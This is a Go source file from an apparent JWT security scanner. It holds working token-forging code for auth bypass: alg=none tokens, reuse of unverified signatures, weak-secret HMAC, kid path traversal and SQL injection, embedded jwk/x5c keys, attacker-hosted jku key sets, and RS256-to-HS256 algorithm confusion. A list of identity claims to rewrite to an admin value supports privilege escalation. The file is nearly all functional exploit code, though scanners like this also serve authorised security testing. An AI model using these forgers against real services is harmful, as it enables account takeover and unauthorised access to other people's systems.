package jwtscan

// Shared JWT forging primitives.
//
// Every signature-bypass technique this package tests (alg=none, weak/
// cracked HMAC secret, kid path-traversal, kid SQL-injection, embedded
// jwk/x5c, jku/x5u key hosting, RS256->HS256 confusion) ultimately
// produces ONE thing: a token the target will treat as validly signed,
// whose claims the attacker chose. A Signer captures exactly that -- "a
// way to mint a token with arbitrary claims that this server accepts" --
// so detection (does the server accept it?) and escalation (now change
// the identity/role claim and reach something new) share one code path
// instead of each technique re-implementing signing.
//
// This file holds no network logic and no verdicts; it only builds
// tokens. headerinject.go, algconfusion.go and the identity-escalation
// driver (escalate.go) consume these builders.

import (
	"crypto"
	"crypto/ecdsa"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math/big"
	"time"
)

// Signer mints a JWT carrying claims that the targeted server is expected
// to accept as validly signed, using one specific technique. Name is a
// human-readable label used in findings. header carries the technique's
// own header fields; the signer merges in alg/kid/jwk/etc. as needed.
type Signer struct {
	Name string
	// Sign returns a complete token for the given claims. baseHeader is
	// the original token's header (so technique-irrelevant fields like
	// "typ" are preserved); the signer overrides what it must.
	Sign func(baseHeader, claims map[string]any) (string, error)
}

func b64(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func encodeSegments(header, claims map[string]any) (signingInput string, err error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", err
	}
	pb, err := json.Marshal(claims)
	if err != nil {
		return "", err
	}
	return b64(hb) + "." + b64(pb), nil
}

func mergeHeader(base map[string]any, over map[string]any, drop ...string) map[string]any {
	h := map[string]any{}
	for k, v := range base {
		h[k] = v
	}
	for _, d := range drop {
		delete(h, d)
	}
	for k, v := range over {
		h[k] = v
	}
	return h
}

// --- symmetric / none ---

// NoneSigner mints an unsigned (alg=none) token. Accepted only by a
// server that honours "none".
func NoneSigner() Signer {
	return Signer{Name: "alg=none", Sign: func(base, claims map[string]any) (string, error) {
		h := mergeHeader(base, map[string]any{"alg": "none"}, "kid", "jwk", "jku", "x5c", "x5u")
		in, err := encodeSegments(h, claims)
		if err != nil {
			return "", err
		}
		return in + ".", nil
	}}
}

// KeepSigSigner mints a token with new claims but REUSES the original
// token's signature bytes verbatim -- accepted only by a server that
// never verifies the signature at all.
func KeepSigSigner(origToken string) Signer {
	_, _, sig, _, _ := Decode(origToken)
	return Signer{Name: "signature not verified", Sign: func(base, claims map[string]any) (string, error) {
		in, err := encodeSegments(base, claims)
		if err != nil {
			return "", err
		}
		return in + "." + b64(sig), nil
	}}
}

// HMACSigner mints an HS256 token signed with secret (a cracked/weak
// signing key, or the empty string for the kid-traversal /dev/null case).
func HMACSigner(secret string, headerOver map[string]any) Signer {
	return Signer{Name: "HS256", Sign: func(base, claims map[string]any) (string, error) {
		h := mergeHeader(base, mergeHeader(map[string]any{"alg": "HS256"}, headerOver))
		return Resign(h, claims, secret)
	}}
}

// KidTraversalSigner points kid at /dev/null and signs HS256 with the
// empty key (the file's content).
func KidTraversalSigner(kid string) Signer {
	s := HMACSigner("", map[string]any{"kid": kid})
	s.Name = "kid path traversal"
	return s
}

// KidSQLiSigner injects a UNION-based kid that returns chosenKey, and
// signs HS256 with chosenKey.
func KidSQLiSigner(kid, chosenKey string) Signer {
	s := HMACSigner(chosenKey, map[string]any{"kid": kid})
	s.Name = "kid SQL injection"
	return s
}

// --- asymmetric key-hosting techniques ---

func signRS(header, claims map[string]any, key *rsa.PrivateKey) (string, error) {
	in, err := encodeSegments(header, claims)
	if err != nil {
		return "", err
	}
	sum := sha256.Sum256([]byte(in))
	sig, err := rsa.SignPKCS1v15(rand.Reader, key, crypto.SHA256, sum[:])
	if err != nil {
		return "", err
	}
	return in + "." + b64(sig), nil
}

func rsaPublicJWK(pub *rsa.PublicKey, kid string) map[string]any {
	return map[string]any{
		"kty": "RSA", "use": "sig", "kid": kid,
		"e": b64(big.NewInt(int64(pub.E)).Bytes()),
		"n": b64(pub.N.Bytes()),
	}
}

// EmbeddedJWKSigner generates a fresh RSA key, embeds its public half in
// the token header's "jwk", and signs RS256 with the private half.
func EmbeddedJWKSigner(kid string) (Signer, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return Signer{}, err
	}
	jwk := rsaPublicJWK(&key.PublicKey, kid)
	return Signer{Name: "embedded jwk", Sign: func(base, claims map[string]any) (string, error) {
		h := mergeHeader(base, map[string]any{"alg": "RS256", "kid": kid, "jwk": jwk}, "x5c", "jku", "x5u")
		return signRS(h, claims, key)
	}}, nil
}

// EmbeddedX5CSigner generates a fresh RSA key and self-signed cert, puts
// the cert in the header's "x5c", and signs RS256 with the key.
func EmbeddedX5CSigner(kid string) (Signer, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return Signer{}, err
	}
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(time.Now().UnixNano()),
		Subject:      pkix.Name{CommonName: "bbtool-jwt-x5c"},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return Signer{}, err
	}
	x5c := []string{base64.StdEncoding.EncodeToString(der)}
	return Signer{Name: "embedded x5c (self-signed certificate)", Sign: func(base, claims map[string]any) (string, error) {
		h := mergeHeader(base, map[string]any{"alg": "RS256", "kid": kid, "x5c": x5c}, "jwk", "jku", "x5u")
		return signRS(h, claims, key)
	}}, nil
}

// JKUSigner references an attacker-hosted JWKS at jwksURL via the token's
// "jku" header and signs RS256 with key (whose public half must be the
// single key served at jwksURL). The caller is responsible for actually
// hosting that JWKS (see native OOB Publish + JWKSDocument).
func JKUSigner(jwksURL, kid string, key *rsa.PrivateKey) Signer {
	return Signer{Name: "jku header injection", Sign: func(base, claims map[string]any) (string, error) {
		h := mergeHeader(base, map[string]any{"alg": "RS256", "kid": kid, "jku": jwksURL}, "jwk", "x5c", "x5u")
		return signRS(h, claims, key)
	}}
}

// JWKSDocument serializes pub as a single-key JWKS document (what an
// attacker hosts at a jku URL).
func JWKSDocument(pub *rsa.PublicKey, kid string) []byte {
	doc := map[string]any{"keys": []map[string]any{rsaPublicJWK(pub, kid)}}
	b, _ := json.Marshal(doc)
	return b
}

// GenerateRSAKey is a thin re-export so callers hosting a JKU document can
// make a matching keypair without importing crypto/rsa themselves.
func GenerateRSAKey() (*rsa.PrivateKey, error) { return rsa.GenerateKey(rand.Reader, 2048) }

// AlgConfusionSigner signs HS256 using pemPublicKey (a PEM-serialized
// RSA/EC public key fetched from the target's JWKS) as the HMAC secret.
func AlgConfusionSigner(pemPublicKey string) Signer {
	s := HMACSigner(pemPublicKey, nil)
	s.Name = "RS256->HS256 algorithm confusion"
	return s
}

// identityClaimNames are the claim keys that carry WHO the token is for --
// the escalation driver rewrites these to an admin value. Ordered most- to
// least-common. Kept distinct from privilegeClaimNames (role/scope), which
// escalate.go handles as a second pass.
var identityClaimNames = []string{"sub", "username", "user", "user_name", "preferred_username", "email", "name", "login", "uid", "userid", "user_id"}

func ecPublicJWK(pub *ecdsa.PublicKey) map[string]any { // reserved for EC jwk hosting
	return map[string]any{"kty": "EC", "crv": pub.Curve.Params().Name}
}

var _ = ecPublicJWK
var _ = fmt.Sprintf
